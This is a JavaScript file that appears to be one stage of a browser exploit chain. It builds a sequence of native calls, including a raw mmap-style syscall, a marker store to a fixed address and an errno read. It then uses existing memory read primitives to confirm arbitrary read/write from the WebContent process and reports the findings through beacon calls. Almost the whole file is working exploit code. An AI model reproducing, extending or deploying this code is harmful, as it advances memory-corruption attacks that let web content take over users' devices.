function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 8: GPU mmap R/W proof. 477 answered from WebContent with a real
// mapping (0x200bf0000 last frame). This frame re-allocates the same
// 2MB block in a fresh process, stores a marker into the LAST frame's
// address (allocator determinism test), and reads both spots back with
// the CSS engine. If the store lands and reads back, the Lua-era heap
// R/W primitive is proven live in the browser lane.
function poc_run() {
  const MARK = 0xdeadbeef;
  const LAST = 0x200bf0000;

  const plan = [];
  plan.push(poc_syscall(0x1dd, [0, 0x200000, 0x33, 0x1002, 0xffffffff, 0]));
  plan.push({ rax: MARK, address: native_context.targets.store_rax, args: [LAST + 0x100] });
  plan.push(poc_call(native_context.targets.errno_fn, []));

  setTimeout(() => {
    try {
      const slot = (k) => BigInt(stage_view.getUint32(RESULT_OFF + k * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + k * 8, true));
      const this_map = slot(1);
      const en = read32(Number(slot(4)));
      let stored = '';
      try {
        stored = '0x' + read32(LAST + 0x100).toString(16);
      } catch (e) {
        stored = 'THROW';
      }
      let head = '';
      try {
        head = '0x' + read32(LAST + 0x40).toString(16);
      } catch (e) {
        head = 'THROW';
      }
      beacon('RW', 'map=0x' + this_map.toString(16) + '|errno=' + en +
        '|stored=' + stored + '|head=' + head);
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
